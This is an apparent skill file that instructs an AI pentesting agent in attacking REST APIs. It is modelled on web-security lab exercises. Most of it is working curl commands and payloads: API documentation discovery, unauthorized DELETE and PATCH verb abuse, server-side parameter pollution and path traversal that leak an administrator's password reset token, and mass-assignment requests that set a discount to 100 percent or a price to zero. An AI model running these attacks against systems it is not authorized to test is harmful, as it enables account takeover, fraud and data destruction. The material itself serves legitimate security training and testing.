---
name: api-testing
description: REST API vulnerability testing — documentation exposure, HTTP verb abuse, server-side parameter pollution (SSPP), mass assignment, shadow endpoints. Load when testing REST/JSON APIs.
---
# SKILL: api-testing
SCOPE: REST API vulnerability testing — documentation exposure, HTTP verb abuse,
       server-side parameter pollution (SSPP), mass assignment, shadow endpoints.
Load when target exposes an API (/api/, /v1/, /rest/, /swagger/) or when
tech stack includes Express, FastAPI, Django REST, Laravel, Spring Boot.

---
## PHASE 0 — API SURFACE DISCOVERY

  # 1. Documentation endpoint bruteforce (always run first):
  for path in api api/ api/v1 api/v2 swagger swagger.json swagger.yaml openapi.json \
              openapi.yaml api-docs api-docs.json docs/api /redoc /scalar /graphql; do
    curl -sk -o /dev/null -w "%{http_code} $path\n" {{TARGET}}/$path
  done

  # 2. JavaScript bundle analysis for hidden routes:
  curl -sk {{TARGET}} | grep -oE '"/api/[^"]*"' | sort -u
  curl -sk {{TARGET}}/static/js/*.js | grep -oE '"/(api|v[0-9]+)/[^"]*"' | sort -u

  # 3. HTTP method enumeration per endpoint (ALWAYS run OPTIONS):
  curl -sk -X OPTIONS {{TARGET}}/api/{{ENDPOINT}} -i | grep -i "^Allow:"
  # Response "Allow: GET, PATCH" → test every non-GET method immediately

  CRITICAL PATTERN: Developer forgot to disable docs in production.
  Look for: Swagger UI HTML, ReDoc HTML, raw JSON with "openapi": "3.0.0"
  When found → enumerate ALL endpoints from the spec → test each for auth bypass.

---
## ATTACK 1 — API DOCUMENTATION EXPOSURE → IDOR VIA VERB ABUSE
# Lab: "Exploiting an API endpoint using documentation"
# Root cause: /api/ endpoint returns interactive Swagger/OpenAPI UI unauthenticated.
#             DELETE /api/user/{username} missing authorization check.

  STEP 1: Discover documentation endpoint:
  GET /api/      → if returns HTML with Swagger UI or JSON schema → FOUND
  GET /api-docs/ → same
  GET /swagger/  → same

  STEP 2: From documentation, identify privileged operations:
  - Look for DELETE, PUT, PATCH methods on user/admin objects
  - Note all endpoints with {id}, {username}, {userId} parameters

  STEP 3: Test privileged verbs with own authenticated session:
  # Example: DELETE user as non-admin
  curl -sk -X DELETE {{TARGET}}/api/user/{{TARGET_USER}} \
    -H "Cookie: session={{SESSION}}" -i

  IMPACT: IDOR + privilege escalation via undocumented but reachable HTTP verb.
  SEVERITY: HIGH (if admin action possible as low-priv user)
  EVIDENCE TO CAPTURE: curl command + 200/204 response + proof of action executed.

---
## ATTACK 2 — SERVER-SIDE PARAMETER POLLUTION (QUERY STRING)
# Lab: "Exploiting server-side parameter pollution in a query string"
# Root cause: User input is passed directly to backend API without encoding/sanitization.
#             Injecting %26 (URL-encoded &) adds extra parameters to backend request.

  DETECTION PROBES (on any user-input field — username, email, id):
  # Inject extra parameter via URL-encoded ampersand:
  username=victim%26x=y          → if "Parameter not supported" → SSPP confirmed
  username=victim%26field=%23    → if "Invalid field" → backend validates field names
  username=victim%26field=email%23 → if 200 OK with email → valid field name found

  SYSTEMATIC FIELD ENUMERATION:
  # When "Invalid field" error confirms field parameter exists, fuzz field values:
  for field in email username password reset_token passwordResetToken id role admin; do
    echo -n "$field: " && curl -sk -X POST {{TARGET}}/forgot-password \
      -d "csrf={{CSRF}}&username=administrator%26field=${field}%23" | head -c 100
    echo
  done

  EXPLOITATION — extract password reset token:
  curl -sk -X POST {{TARGET}}/forgot-password \
    -d "csrf={{CSRF}}&username=administrator%26field=reset_token%23"
  # If response: {"type":"reset_token","result":"<TOKEN>"} → CRITICAL

  THEN: Use token to reset password:
  GET {{TARGET}}/forgot-password?reset_token={{TOKEN}}

  KEY INDICATORS:
  - Error message: "Parameter not supported" → backend strict on params
  - Error message: "Invalid field" → field parameter exists, needs correct value
  - Check JS files for parameter hints: /static/js/forgotPassword.js

  SEVERITY: CRITICAL (admin account takeover via reset token leak)

---
## ATTACK 3 — SHADOW/UNUSED API ENDPOINT (OPTIONS + PATCH ABUSE)
# Lab: "Finding and exploiting an unused API endpoint"
# Root cause: PATCH method on price endpoint missing role/admin validation.
#             Shadow endpoint reachable but not linked in UI.

  METHODOLOGY — OPTIONS-FIRST APPROACH:
  # For every discovered endpoint, ALWAYS send OPTIONS request:
  curl -sk -X OPTIONS {{TARGET}}/api/{{ENDPOINT}} -i | grep "Allow:"
  # If Allow header includes PATCH, PUT, DELETE → test immediately

  EXPLOITATION WORKFLOW (progressive error-driven):
  # Step 1: OPTIONS to discover methods:
  OPTIONS /api/products/1/price → Allow: GET, PATCH

  # Step 2: Attempt PATCH (unauthenticated — expect 401):
  curl -sk -X PATCH {{TARGET}}/api/products/1/price -i
  # 401 Unauthorized → need auth. Login first.

  # Step 3: Retry with session (may get content-type error):
  curl -sk -X PATCH {{TARGET}}/api/products/1/price \
    -H "Cookie: session={{SESSION}}" -i
  # "Only 'application/json' Content-Type is supported" → add header

  # Step 4: Add Content-Type, expect parameter error:
  curl -sk -X PATCH {{TARGET}}/api/products/1/price \
    -H "Cookie: session={{SESSION}}" -H "Content-Type: application/json" \
    -d '{}' -i
  # "'price' parameter missing in body" → error reveals required parameter

  # Step 5: Supply price=0:
  curl -sk -X PATCH {{TARGET}}/api/products/1/price \
    -H "Cookie: session={{SESSION}}" -H "Content-Type: application/json" \
    -d '{"price":0}' -i
  # 200 OK + {"price":"$0.00"} → EXPLOITED

  PATTERN: Each error reveals next required parameter → follow error chain to exploitation.
  SEVERITY: HIGH (price/data manipulation)

---
## ATTACK 4 — MASS ASSIGNMENT
# Lab: "Exploiting a mass assignment vulnerability"
# Root cause: Framework maps entire request JSON to database object without allowlist.
#             Fields visible in GET response can be modified via POST/PUT/PATCH.

  DETECTION — MIRROR-AND-MODIFY:
  # Step 1: GET the resource to see all fields in response:
  curl -sk {{TARGET}}/api/checkout -H "Cookie: session={{SESSION}}"
  # Response: {"chosen_discount":{"percentage":0},"chosen_products":[...]}

  # Step 2: Send OPTIONS to find writable methods:
  curl -sk -X OPTIONS {{TARGET}}/api/checkout -i | grep Allow:
  # Allow: GET, POST → POST is writable

  # Step 3: Mirror GET response as POST body (framework accepts all fields):
  curl -sk -X POST {{TARGET}}/api/checkout \
    -H "Cookie: session={{SESSION}}" -H "Content-Type: application/json" \
    -d '{"chosen_discount":{"percentage":0},"chosen_products":[{"product_id":"1","quantity":1}]}'

  # Step 4: Modify the hidden field (increase discount to 100):
  curl -sk -X POST {{TARGET}}/api/checkout \
    -H "Cookie: session={{SESSION}}" -H "Content-Type: application/json" \
    -d '{"chosen_discount":{"percentage":100},"chosen_products":[{"product_id":"1","quantity":1}]}'
  # 201 Created + Location: /cart/order-confirmation → EXPLOITED

  WHAT TO LOOK FOR IN GET RESPONSE:
  - Boolean flags: is_admin, is_verified, is_premium, email_verified
  - Numeric discounts: percentage, discount_amount, price_override
  - Role fields: role, access_level, account_type
  - Credit/balance: credit, balance, store_credit

  ALWAYS test: send GET response fields back in POST/PUT/PATCH → observe if extra
  fields are accepted silently without 400 error.

  SEVERITY: HIGH (business logic bypass, free product, privilege escalation)

---
## ATTACK 5 — SERVER-SIDE PARAMETER POLLUTION (REST URL / PATH)
# Lab: "Exploiting server-side parameter pollution in a REST URL"
# Root cause: Frontend assembles URL for internal API using unsanitized user input.
#             Path traversal exposes internal openapi.json → reveals hidden endpoints.

  STEP 1 — Probe path behavior with path traversal:
  # In any username/id field that gets embedded into URL path:
  username=./administrator    → 200 (normalizes to same level)
  username=../administrator   → 404 "Invalid route"
  username=../../../../%23    → 500 Internal Error (traversed too far, hit file system)

  STEP 2 — Find internal API spec via traversal + openapi.json:
  username=../../../../openapi.json%23
  # 500 response body contains leaked openapi.json content:
  # → reveals: /api/internal/v1/users/{username}/field/{field}

  STEP 3 — Field enumeration on internal endpoint:
  username=administrator/field/email%23            → 200 (email field valid)
  username=administrator/field/passwordResetToken%23 → 400 "v1 only supports email"
  # Error reveals version constraint → try v1 directly:
  username=../../v1/users/administrator/field/passwordResetToken%23
  # 200 OK + {"type":"passwordResetToken","result":"<TOKEN>"}

  STEP 4 — Use token to reset admin password:
  GET {{TARGET}}/forgot-password?passwordResetToken={{TOKEN}}

  KEY TECHNIQUES:
  # Probe characters to test parsing:
  %23  = # (fragment — truncates URL at server)
  %26  = & (parameter separator)
  ./   = same directory (server sometimes normalizes differently)
  ../  = parent directory traversal
  ../../../../  = multi-level traversal

  ALWAYS check JS files loaded by the page (/static/js/forgotPassword.js etc.)
  for hints about token parameter names and internal URL patterns.

  SEVERITY: CRITICAL (admin account takeover)

---
## AUTOMATION PATTERNS (MCP execute)

  # Quick API surface check:
  for m in GET POST PUT PATCH DELETE OPTIONS HEAD; do
    r=$(curl -sk -X $m {{TARGET}}/api/{{ENDPOINT}} -H "Cookie: session={{SESSION}}" \
      -H "Content-Type: application/json" -d '{}' -o /dev/null -w "%{http_code}")
    echo "$m /api/{{ENDPOINT}} → $r"
  done

  # Mass assignment field injection template:
  # Take any GET response JSON → replay as POST/PUT body → then modify each field

  # SSPP field brute via curl loop (max 15 attempts per anti-bruteforce rule):
  for f in email username role admin password reset_token passwordResetToken id status; do
    r=$(curl -sk -X POST {{TARGET}}/forgot-password \
      -d "csrf={{CSRF}}&username=administrator%26field=${f}%23" | tr -d '\n')
    echo "$f → $r"
    sleep 0.3
  done

---
## ROUTING
  GraphQL endpoint found         → read /root/.opencode/skills/graphql-pentest/SKILL.md
  IDOR/access control needed     → read /root/.opencode/skills/web-access-control/SKILL.md
  SSRF via URL parameter         → read /root/.opencode/skills/web-ssrf/SKILL.md
  JWT found in API responses     → read /root/.opencode/skills/auth-session/SKILL.md
  Finding qualification needed   → read /root/.opencode/skills/finding-qualification/SKILL.md
